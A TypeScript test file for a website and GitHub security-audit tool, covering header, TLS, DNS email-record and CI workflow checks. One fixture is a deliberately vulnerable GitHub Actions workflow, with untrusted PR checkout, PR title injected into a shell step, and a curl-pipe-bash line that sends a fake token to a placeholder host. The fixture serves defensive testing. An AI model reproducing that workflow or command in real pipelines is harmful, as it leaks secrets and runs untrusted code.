import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import {
  SAMPLE_GITHUB_AUDIT_JSON,
  SAMPLE_WEBSITE_SNAPSHOT,
  auditGitHubActionsYaml,
  auditGitHubRepoJson,
  auditWebsiteSnapshot,
  auditWorkspaceWorkflows,
  exportGitHubAuditJson,
  exportGitHubAuditMarkdown,
  exportUnifiedInfoSecDossierMarkdown,
  exportWebsiteAuditJson,
  exportWebsiteAuditMarkdown,
  generateGitHubAuditScript,
  generateWebsiteAuditScript,
  normalizeGitHubRepoSlug,
  runLiveWebsiteAudit,
  scoreToGrade,
  validateAuditUrl,
} from './liveAudit';
import { runLocalAudit } from './analyzer';
import { SAMPLE_WORKSPACES } from '../data/samples';

test('validates website URLs and normalizes GitHub owner/repo slugs', () => {
  const okUrl = validateAuditUrl('complyos.online/');
  assert.equal(okUrl.valid, true);
  if (okUrl.valid) {
    assert.equal(okUrl.url, 'https://complyos.online');
    assert.equal(okUrl.hostname, 'complyos.online');
  }
  assert.equal(validateAuditUrl('ftp://bad.host').valid, false);
  assert.equal(validateAuditUrl('').valid, false);

  const okRepo = normalizeGitHubRepoSlug('https://github.com/mnijhara/Compy-OS.git');
  assert.equal(okRepo.valid, true);
  if (okRepo.valid) assert.equal(okRepo.slug, 'mnijhara/Compy-OS');
  assert.equal(normalizeGitHubRepoSlug('not-a-repo').valid, false);
});

test('audits live website snapshot JSON including redirect chain, headers, TLS expiry, security.txt, and robots.txt', () => {
  const result = auditWebsiteSnapshot({
    targetUrl: 'https://portal.example-corp.internal',
    rawHeaders: SAMPLE_WEBSITE_SNAPSHOT,
  });
  const ids = new Set(result.findings.map((f) => f.id));
  assert.equal(result.statusChain.length, 2);
  assert.ok(result.finalHeaders.startsWith('HTTP/2 200 OK'));
  assert.equal(ids.has('hdr-cors-critical'), true);
  assert.equal(ids.has('hdr-cache-auth'), true);
  assert.equal(ids.has('web-tls-expiring-soon'), true);
  assert.equal(ids.has('web-security-txt-expired'), true);
  assert.equal(ids.has('web-robots-disclosure'), true);
  assert.ok(result.score < 50);
  assert.ok(result.hardeningSnippets.htaccess.includes('Strict-Transport-Security'));
  assert.ok(exportWebsiteAuditMarkdown(result).includes('portal.example-corp.internal'));
  const webJson = JSON.parse(exportWebsiteAuditJson(result));
  assert.equal(webJson.hostname, 'portal.example-corp.internal');
  assert.equal(webJson.grade, result.grade);

  // Plaintext HTTP, legacy TLSv1.1, and security.txt missing Contact:
  const insecure = auditWebsiteSnapshot({
    targetUrl: 'http://legacy.example.com',
    rawHeaders: 'HTTP/1.1 200 OK\nContent-Type: text/html',
    tlsProtocol: 'TLSv1.1',
    tlsDaysRemaining: -2,
    securityTxt: 'Expires: 2029-01-01T00:00:00.000Z',
  });
  const insecureIds = new Set(insecure.findings.map((f) => f.id));
  const insecureCodes = new Set(insecure.findings.map((f) => f.code));
  assert.equal(insecureIds.has('web-no-https'), true);
  assert.equal(insecureCodes.has('WEB-HTTPS-001'), true);
  assert.equal(insecureIds.has('web-tls-legacy'), true);
  assert.equal(insecureCodes.has('WEB-TLS-001'), true);
  assert.equal(insecureIds.has('web-tls-expired'), true);
  assert.equal(insecureCodes.has('WEB-TLS-002'), true);
  assert.equal(insecureIds.has('web-security-txt-incomplete'), true);
  assert.equal(insecureCodes.has('WEB-SECTXT-002'), true);

  const clean = auditWebsiteSnapshot({
    targetUrl: 'https://secure.example.com',
    rawHeaders: `HTTP/2 200 OK
Strict-Transport-Security: max-age=31536000; includeSubDomains; preload
Content-Security-Policy: default-src 'self'; frame-ancestors 'none'; object-src 'none'
X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin
Permissions-Policy: camera=()
Cross-Origin-Opener-Policy: same-origin
Cross-Origin-Resource-Policy: same-origin
Cache-Control: no-store
Set-Cookie: sid=abc; HttpOnly; Secure; SameSite=Lax`,
    tlsProtocol: 'TLSv1.3',
    tlsDaysRemaining: 80,
    securityTxt: 'Contact: mailto:sec@example.com\nExpires: 2029-01-01T00:00:00.000Z',
    robotsTxt: 'User-agent: *\nDisallow:',
  });
  assert.equal(clean.findings.length, 0);
  assert.equal(clean.grade, 'A+');
  assert.equal(scoreToGrade(95), 'A+');
});

test('audits GitHub Actions YAML (GHA-001..007) and repository governance JSON with secret redaction', () => {
  const fakeToken = `${'ghp'}_${'A1B2C3D4E5F6G7H8I9J0K1L2M3N4O5P6Q7R8'}`;
  const wfFindings = auditGitHubActionsYaml(
    '.github/workflows/bad.yml',
    `name: Bad
on: [pull_request_target]
permissions:
  id-token: write
jobs:
  t:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@main
        with:
          ref: \${{ github.event.pull_request.head.sha }}
      - run: echo "\${{ github.event.pull_request.title }}"
      - run: curl -fsSL https://example.invalid/install.sh?tok=${fakeToken} | bash`
  );
  const wfCodes = new Set(wfFindings.map((f) => f.code));
  assert.equal(wfCodes.has('GHA-001'), true);
  assert.equal(wfCodes.has('GHA-002'), true);
  assert.equal(wfCodes.has('GHA-004'), true);
  assert.equal(wfCodes.has('GHA-005'), true);
  assert.equal(wfCodes.has('GHA-006'), true);
  assert.equal(wfCodes.has('GHA-007'), true);
  assert.ok(wfFindings.some((f) => f.severity === 'critical' && f.title.includes('pull_request_target')));
  const curlFinding = wfFindings.find((f) => f.code === 'GHA-005');
  assert.ok(curlFinding && !curlFinding.observed.includes(fakeToken), 'Secrets must be redacted in observed workflow line');

  const writeAllFindings = auditGitHubActionsYaml(
    '.github/workflows/wa.yml',
    'name: WA\npermissions: write-all\njobs:\n  t:\n    timeout-minutes: 10\n    steps:\n      - run: echo ok'
  );
  assert.ok(writeAllFindings.some((f) => f.code === 'GHA-003' && f.title.includes('write-all')));
  assert.ok(!writeAllFindings.some((f) => f.code === 'GHA-007'));

  const ghResult = auditGitHubRepoJson(SAMPLE_GITHUB_AUDIT_JSON);
  assert.equal(ghResult.repo, 'acme-corp/payments-gateway');
  assert.equal(ghResult.workflowsScanned, 1);
  assert.ok(ghResult.findings.some((f) => f.code === 'GH-SEC-002'));
  assert.ok(ghResult.findings.some((f) => f.code === 'GH-BP-002'));
  assert.ok(ghResult.findings.some((f) => f.code === 'GH-BP-003'));
  assert.ok(ghResult.findings.some((f) => f.code === 'GH-DEP-002'));
  const ghMd = exportGitHubAuditMarkdown(ghResult);
  assert.ok(ghMd.includes('acme-corp/payments-gateway'));
  assert.ok(ghMd.includes('`GH-BP-002`'));
  assert.ok(ghMd.includes('`GHA-007`'));
  const ghJson = JSON.parse(exportGitHubAuditJson(ghResult));
  assert.equal(ghJson.repo, 'acme-corp/payments-gateway');
  assert.equal(ghJson.workflowsScanned, 1);

  const wsWf = auditWorkspaceWorkflows([
    { path: '.github/workflows/ci.yml', content: 'name: CI\npermissions:\n  contents: read\njobs:\n  a:\n    steps:\n      - uses: actions/checkout@v7\n' },
  ]);
  assert.equal(wsWf.workflowFiles.length, 1);

  const codeReport = runLocalAudit(SAMPLE_WORKSPACES[0].files, {
    projectName: SAMPLE_WORKSPACES[0].name,
    sourceType: 'sample',
  });
  const webResult = auditWebsiteSnapshot({ targetUrl: 'https://portal.example-corp.internal', rawHeaders: SAMPLE_WEBSITE_SNAPSHOT });
  const dossier = exportUnifiedInfoSecDossierMarkdown({
    codeReport,
    websiteResult: webResult,
    githubResult: ghResult,
  });
  assert.ok(dossier.includes('Executive 3-Pillar Scorecard'));
  assert.ok(dossier.includes('Source Code'));
  assert.ok(dossier.includes('Live Website'));
  assert.ok(dossier.includes('GitHub / CI'));
});

test('generated website and GitHub collector .mjs scripts pass node --check syntax validation', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'comply-os-ext-'));
  try {
    const webPath = path.join(tmpDir, 'web.mjs');
    const ghPath = path.join(tmpDir, 'gh.mjs');
    fs.writeFileSync(webPath, generateWebsiteAuditScript('https://complyos.online'), 'utf8');
    fs.writeFileSync(ghPath, generateGitHubAuditScript('mnijhara/Compy-OS'), 'utf8');
    execFileSync(process.execPath, ['--check', webPath]);
    execFileSync(process.execPath, ['--check', ghPath]);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('runLiveWebsiteAudit handles valid response, SSRF error JSON, non-JSON fallback, and invalid URLs', async () => {
  const bad = await runLiveWebsiteAudit('ftp://invalid.host');
  assert.equal(bad.ok, false);

  const ok = await runLiveWebsiteAudit('https://example.com', async () =>
    new Response(
      JSON.stringify({
        tool: 'Comply OS Website Audit',
        mode: 'server-passive',
        targetUrl: 'https://example.com',
        checkedAt: '2026-12-28T00:00:00.000Z',
        rawHeaders: 'HTTP/2 200 OK\nStrict-Transport-Security: max-age=31536000; includeSubDomains',
        tlsProtocol: 'TLSv1.3',
        tlsDaysRemaining: 90,
        securityTxt: '',
        robotsTxt: '',
      }),
      { status: 200, headers: { 'Content-Type': 'application/json' } }
    )
  );
  assert.equal(ok.ok, true);
  if (ok.ok) {
    assert.equal(ok.snapshot.tlsProtocol, 'TLSv1.3');
    const graded = auditWebsiteSnapshot({ targetUrl: ok.snapshot.targetUrl, rawHeaders: ok.rawJson });
    assert.equal(graded.isHttps, true);
  }

  const ssrf = await runLiveWebsiteAudit('https://internal.example.com', async () =>
    new Response(JSON.stringify({ error: 'Target domain resolves to a private or reserved IP address.' }), {
      status: 403,
      headers: { 'Content-Type': 'application/json' },
    })
  );
  assert.equal(ssrf.ok, false);
  if (!ssrf.ok) assert.ok(ssrf.error.includes('private'));

  const htmlFallback = await runLiveWebsiteAudit('https://example.com', async () =>
    new Response('<!doctype html><html><body>Not PHP</body></html>', { status: 404 })
  );
  assert.equal(htmlFallback.ok, false);
  if (!htmlFallback.ok) assert.equal(htmlFallback.unavailable, true);
});

test('buildExecutiveAuditSummary returns plain-English verdicts and top 3 priorities', async () => {
  const { buildExecutiveAuditSummary } = await import('./liveAudit');
  const good = buildExecutiveAuditSummary({
    subject: 'website',
    score: 80,
    bySeverity: { critical: 0, high: 0, medium: 2, low: 4 },
    findings: [
      { id: '1', source: 'headers', severity: 'medium', title: 'Weak CSP', observed: 'x', impact: 'y', remediation: 'z' },
      { id: '2', source: 'headers', severity: 'medium', title: 'No framing', observed: 'x', impact: 'y', remediation: 'z' },
      { id: '3', source: 'headers', severity: 'low', title: 'No referrer', observed: 'x', impact: 'y', remediation: 'z' },
      { id: '4', source: 'headers', severity: 'low', title: 'No permissions', observed: 'x', impact: 'y', remediation: 'z' },
    ],
  });
  assert.equal(good.verdictLabel, 'Good Baseline');
  assert.equal(good.topPriorities.length, 3);
  assert.ok(good.headline.includes('4 medium/low'));

  const highRisk = buildExecutiveAuditSummary({
    subject: 'repository',
    score: 20,
    bySeverity: { critical: 1, high: 0, medium: 0, low: 0 },
    findings: [{ id: 'c1', source: 'workflow', severity: 'critical', title: 'Bad trigger', observed: 'x', impact: 'y', remediation: 'z' }],
  });
  assert.equal(highRisk.verdictLabel, 'High Risk');

  const strong = buildExecutiveAuditSummary({
    subject: 'website',
    score: 100,
    bySeverity: { critical: 0, high: 0, medium: 0, low: 0 },
    findings: [],
  });
  assert.equal(strong.verdictLabel, 'Strong Posture');
});

test('submitDetailedAuditSubscription validates email, handles success, server error, and offline fallback', async () => {
  const { submitDetailedAuditSubscription } = await import('./liveAudit');
  const invalid = await submitDetailedAuditSubscription({
    email: 'not-an-email',
    targetUrl: 'https://example.com',
    plan: 'one_time',
  });
  assert.equal(invalid.ok, false);

  const ok = await submitDetailedAuditSubscription(
    { email: 'CISO@Company.com', targetUrl: 'https://example.com', plan: 'monitoring', grade: 'B', score: 80 },
    async () =>
      new Response(
        JSON.stringify({
          ok: true,
          id: 'sub_abc123',
          plan: 'monitoring',
          email: 'ciso@company.com',
          targetUrl: 'https://example.com',
          createdAt: '2026-12-28T05:15:00.000Z',
        }),
        { status: 200, headers: { 'Content-Type': 'application/json' } }
      )
  );
  assert.equal(ok.ok, true);
  if (ok.ok) {
    assert.equal(ok.id, 'sub_abc123');
    assert.equal(ok.plan, 'monitoring');
  }

  const rateLimited = await submitDetailedAuditSubscription(
    { email: 'user@example.com', targetUrl: 'https://example.com', plan: 'one_time' },
    async () => new Response(JSON.stringify({ error: 'Too many requests.' }), { status: 429 })
  );
  assert.equal(rateLimited.ok, false);
  if (!rateLimited.ok) assert.ok(rateLimited.error.includes('Too many'));

  const fallback = await submitDetailedAuditSubscription(
    { email: 'user@example.com', targetUrl: 'https://example.com', plan: 'one_time' },
    async () => new Response('<html>404</html>', { status: 404 })
  );
  assert.equal(fallback.ok, false);
  if (!fallback.ok) assert.equal(fallback.unavailable, true);
});

test('grades Email DNS (SPF, DMARC, DKIM, CAA), exports DPDP Rule 6 mappings, portfolio CSV/MD, and hides samples in dossier', async () => {
  const {
    exportPortfolioCsv,
    exportPortfolioMarkdown,
    exportUnifiedInfoSecDossierMarkdown,
    exportWebsiteAuditJson,
    auditWebsiteSnapshot,
  } = await import('./liveAudit');

  const missingDns = auditWebsiteSnapshot({
    targetUrl: 'https://campus.example.edu.in',
    rawHeaders: 'HTTP/2 200 OK\nStrict-Transport-Security: max-age=31536000; includeSubDomains',
    dns: {
      domain: 'example.edu.in',
      spf: [],
      dmarc: [],
      caa: [],
      dkimSelectorsFound: [],
      mxCount: 2,
    },
  });
  const codes = new Set(missingDns.findings.map((f) => f.code));
  assert.equal(codes.has('DNS-SPF-001'), true);
  assert.equal(codes.has('DNS-DMARC-001'), true);
  assert.equal(codes.has('DNS-DKIM-001'), true);
  assert.equal(codes.has('DNS-CAA-001'), true);

  const jsonExport = JSON.parse(exportWebsiteAuditJson(missingDns));
  assert.equal(jsonExport.schemaVersion, '1.14.0');
  assert.equal(jsonExport.scoringVersion, 'web-2026.12.4');
  assert.ok(jsonExport.scope.includes('email DNS'));
  const spfJson = jsonExport.findings.find((f: { code?: string }) => f.code === 'DNS-SPF-001');
  assert.ok(spfJson?.frameworks?.dpdpRule6.includes('Rule 6'));

  const csv = exportPortfolioCsv([
    {
      url: missingDns.targetUrl,
      hostname: missingDns.hostname,
      status: 'ok',
      checkedAt: '2026-12-28T08:00:00.000Z',
      result: missingDns,
    },
  ]);
  assert.ok(csv.includes('DPDP_Rule_6_Controls'));
  assert.ok(csv.includes('DNS-SPF-001'));
  const md = exportPortfolioMarkdown([
    {
      url: missingDns.targetUrl,
      hostname: missingDns.hostname,
      status: 'ok',
      checkedAt: '2026-12-28T08:00:00.000Z',
      result: missingDns,
    },
  ]);
  assert.ok(md.includes('campus.example.edu.in'));
  assert.ok(md.includes('Missing'));

  const dossier = exportUnifiedInfoSecDossierMarkdown({
    codeReport: {
      projectName: 'Payments Web Portal',
      sourceType: 'sample',
      summary: { totalFilesScanned: 5, activeFindings: 10, suppressedFindings: 0, bySeverity: { critical: 2, high: 3, medium: 3, low: 2 } },
    },
    websiteResult: missingDns,
    githubResult: null,
    isWebSample: false,
    isGhSample: true,
  });
  assert.ok(dossier.includes('Not scanned yet (sample demo hidden)'));
  assert.ok(!dossier.includes('Payments Web Portal'));
});

test('flags duplicate SPF/DMARC as invalid PermError everywhere, gives sends-no-mail advice for MX=0, stamps scoringVersion/sub-scores, and builds trustee Group Summary', async () => {
  const {
    WEB_SCORING_VERSION,
    auditWebsiteSnapshot,
    buildPortfolioGroupSummary,
    classifyDmarcStatus,
    classifySpfStatus,
    exportPortfolioCsv,
    exportPortfolioMarkdown,
  } = await import('./liveAudit');

  const dupSpf = auditWebsiteSnapshot({
    targetUrl: 'https://mkesimsr.ac.in',
    rawHeaders: 'HTTP/2 200 OK\nStrict-Transport-Security: max-age=31536000; includeSubDomains',
    dns: {
      domain: 'mkesimsr.ac.in',
      spf: [
        'v=spf1 include:_spf.google.com ~all',
        'v=spf1 include:email-messaging.com -all',
      ],
      dmarc: [],
      caa: [],
      dkimSelectorsFound: [],
      mxCount: 5,
    },
  });
  assert.equal(dupSpf.scoringVersion, WEB_SCORING_VERSION);
  assert.equal(classifySpfStatus(dupSpf.dns).state, 'duplicate');
  assert.equal(classifySpfStatus(dupSpf.dns).label, 'Duplicate (2 records)');
  assert.ok(dupSpf.findings.some((f) => f.id === 'dns-spf-multiple' && f.severity === 'high'));
  assert.ok(dupSpf.score >= Math.min(dupSpf.webOnlyScore, dupSpf.dnsScore ?? 100) && dupSpf.score <= Math.max(dupSpf.webOnlyScore, dupSpf.dnsScore ?? 0), 'Overall must be the weighted average of its parts');

  const noMail = auditWebsiteSnapshot({
    targetUrl: 'https://mkeses.ac.in',
    rawHeaders: 'HTTP/2 200 OK\nStrict-Transport-Security: max-age=31536000; includeSubDomains',
    dns: {
      domain: 'mkeses.ac.in',
      spf: [],
      dmarc: [],
      caa: [],
      dkimSelectorsFound: [],
      mxCount: 0,
    },
  });
  const noMailSpf = noMail.findings.find((f) => f.id === 'dns-spf-missing');
  const noMailDmarc = noMail.findings.find((f) => f.id === 'dns-dmarc-missing');
  assert.ok(noMailSpf?.fixCommand?.includes('v=spf1 -all'));
  assert.equal(noMailSpf?.title, 'No SPF record');
  assert.ok(noMailSpf?.impact.includes('sends no mail'));
  assert.equal(noMailSpf?.severity, 'high');
  assert.equal(noMailDmarc?.title, 'No DMARC record');
  assert.equal(noMailDmarc?.severity, 'high');
  assert.ok(noMailDmarc?.fixCommand?.includes('p=reject'));
  assert.equal(noMail.findings.find((f) => f.id === 'dns-dkim-not-found'), undefined);

  const dupDmarcDns = {
    domain: 'dup.example.in',
    spf: ['v=spf1 -all'],
    dmarc: ['v=DMARC1; p=none', 'v=DMARC1; p=reject'],
    caa: [],
    dkimSelectorsFound: [],
    mxCount: 0,
  };
  assert.equal(classifyDmarcStatus(dupDmarcDns).state, 'duplicate');

  const entries = [
    { url: dupSpf.targetUrl, hostname: dupSpf.hostname, status: 'ok' as const, checkedAt: '2026-12-28T10:00:00Z', result: dupSpf },
    { url: noMail.targetUrl, hostname: noMail.hostname, status: 'ok' as const, checkedAt: '2026-12-28T10:00:00Z', result: noMail },
  ];
  const gs = buildPortfolioGroupSummary(entries);
  assert.equal(gs.spfDuplicateCount, 1);
  assert.equal(gs.spfMissingCount, 1);
  assert.equal(gs.dmarcMissingCount, 2);
  assert.ok(gs.headline.includes('All 2 scanned sites lack an enforced DMARC policy'));
  assert.ok(gs.takeaways.some((t) => t.includes('mkesimsr.ac.in') && t.includes('duplicate SPF')));
  assert.ok(gs.takeaways.some((t) => t.includes('mkeses.ac.in') && t.includes('v=spf1 -all')));

  const csv = exportPortfolioCsv(entries);
  assert.ok(csv.includes('Duplicate (2 records)'));
  assert.ok(csv.includes('Scoring_Version'));
  assert.ok(csv.includes('Web_Only_Score'));
  const md = exportPortfolioMarkdown(entries);
  assert.ok(md.includes('## Group Summary'));
  assert.ok(md.includes('Duplicate (2 records)'));
  assert.ok(!md.includes('| OK |'));
});

test('v1.14.0 detects SPF >10 lookups, deprecated ptr, DMARC pct=0/partial, invalid TLS cert, and missing http:// redirect', async () => {
  const {
    auditWebsiteSnapshot,
    classifyDmarcStatus,
    classifySpfStatus,
    countSpfDnsLookups,
    exportWebsiteAuditJson,
  } = await import('./liveAudit');

  const spf11 = 'v=spf1 include:a.com include:b.com include:c.com include:d.com include:e.com include:f.com include:g.com include:h.com include:i.com include:j.com include:k.com ~all';
  assert.equal(countSpfDnsLookups(spf11), 11);

  const audited = auditWebsiteSnapshot({
    targetUrl: 'https://hardening.example.in',
    rawHeaders: 'HTTP/2 200 OK\nStrict-Transport-Security: max-age=31536000; includeSubDomains',
    tlsProtocol: 'TLSv1.3',
    tlsDaysRemaining: 60,
    tlsCertValid: false,
    tlsCertError: 'self-signed certificate',
    tlsIssuer: 'Untrusted Self-Signed',
    httpRedirectsToHttps: false,
    dns: {
      domain: 'hardening.example.in',
      spf: [spf11],
      dmarc: ['v=DMARC1; p=reject; pct=25'],
      caa: ['0 issue "letsencrypt.org"'],
      dkimSelectorsFound: ['google'],
      mxCount: 1,
    },
  });
  const codes = new Set(audited.findings.map((f) => f.code));
  assert.equal(codes.has('DNS-SPF-003'), true);
  assert.equal(codes.has('DNS-DMARC-003'), true);
  assert.equal(codes.has('WEB-TLS-005'), true);
  assert.equal(codes.has('WEB-HTTPS-002'), true);
  assert.equal(classifySpfStatus(audited.dns).label, 'Too many lookups (11/10)');
  assert.equal(classifyDmarcStatus(audited.dns).state, 'partial');
  assert.equal(classifyDmarcStatus(audited.dns).label, 'p=reject (25%)');

  const exported = JSON.parse(exportWebsiteAuditJson(audited));
  assert.equal(exported.tlsCertValid, false);
  assert.equal(exported.tlsIssuer, 'Untrusted Self-Signed');
  assert.equal(exported.httpRedirectsToHttps, false);

  const ptrAndPctZero = auditWebsiteSnapshot({
    targetUrl: 'https://legacy-dns.example.in',
    rawHeaders: 'HTTP/2 200 OK\nStrict-Transport-Security: max-age=31536000; includeSubDomains',
    dns: {
      domain: 'legacy-dns.example.in',
      spf: ['v=spf1 ptr ip4:203.0.113.1 ~all'],
      dmarc: ['v=DMARC1; p=quarantine; pct=0'],
      caa: [],
      dkimSelectorsFound: [],
      mxCount: 1,
    },
  });
  assert.ok(ptrAndPctZero.findings.some((f) => f.code === 'DNS-SPF-004'));
  assert.ok(ptrAndPctZero.findings.some((f) => f.id === 'dns-dmarc-pct-zero'));
  assert.equal(classifyDmarcStatus(ptrAndPctZero.dns).state, 'monitor');
  assert.equal(classifyDmarcStatus(ptrAndPctZero.dns).label, 'p=quarantine (pct=0%)');
});



test('overall score is the 60/40 weighted average of sub-scores and missing SPF+DMARC cannot grade A', async () => {
  const { auditWebsiteSnapshot, combineWebsiteScores, scoreToGrade } = await import('./liveAudit');

  // The reported sample: parts 92 and 86 must not show overall 78.
  assert.equal(combineWebsiteScores(92, 86), 90);
  assert.equal(combineWebsiteScores(92, null), 92);
  assert.equal(combineWebsiteScores(100, 76), 90);
  assert.equal(combineWebsiteScores(0, 0), 0);

  const cleanHeaders = `HTTP/2 200 OK
Strict-Transport-Security: max-age=31536000; includeSubDomains; preload
Content-Security-Policy: default-src 'self'; frame-ancestors 'none'; object-src 'none'
X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin
Permissions-Policy: camera=()
Cross-Origin-Opener-Policy: same-origin
Cross-Origin-Resource-Policy: same-origin
Cache-Control: no-store
Set-Cookie: sid=abc; HttpOnly; Secure; SameSite=Lax`;
  const base = {
    targetUrl: 'https://mail.example.in',
    rawHeaders: cleanHeaders,
    tlsProtocol: 'TLSv1.3',
    tlsDaysRemaining: 80,
    securityTxt: 'Contact: mailto:sec@example.in\nExpires: 2029-01-01T00:00:00.000Z',
    robotsTxt: 'User-agent: *\nDisallow:',
  };

  // No MX, no SPF, no DMARC, CAA present: email = 100 - 12 - 12 = 76 (B), never A.
  const noMail = auditWebsiteSnapshot({
    ...base,
    dns: { domain: 'example.in', spf: [], dmarc: [], caa: ['0 issue "letsencrypt.org"'], dkimSelectorsFound: [], mxCount: 0 },
  });
  assert.equal(noMail.dnsScore, 76);
  assert.equal(scoreToGrade(noMail.dnsScore ?? 0), 'B');
  assert.equal(noMail.score, combineWebsiteScores(noMail.webOnlyScore, noMail.dnsScore));
  assert.equal(noMail.grade, scoreToGrade(noMail.score));
  const titles = noMail.findings.map((f) => f.title);
  assert.ok(titles.includes('No SPF record'));
  assert.ok(titles.includes('No DMARC record'));

  // With MX (and DKIM/CAA also missing) email score is lower still.
  const withMail = auditWebsiteSnapshot({
    ...base,
    dns: { domain: 'example.in', spf: [], dmarc: [], caa: [], dkimSelectorsFound: [], mxCount: 2 },
  });
  assert.ok((withMail.dnsScore ?? 100) <= 76);
  assert.notEqual(scoreToGrade(withMail.dnsScore ?? 0), 'A');
  assert.equal(withMail.findings.find((f) => f.id === 'dns-spf-missing')?.severity, 'high');
  assert.equal(withMail.findings.find((f) => f.id === 'dns-dmarc-missing')?.severity, 'high');
  assert.equal(withMail.score, combineWebsiteScores(withMail.webOnlyScore, withMail.dnsScore));

  // No DNS data: overall is the website score alone.
  const noDns = auditWebsiteSnapshot({ ...base });
  assert.equal(noDns.dnsScore, null);
  assert.equal(noDns.score, noDns.webOnlyScore);
});
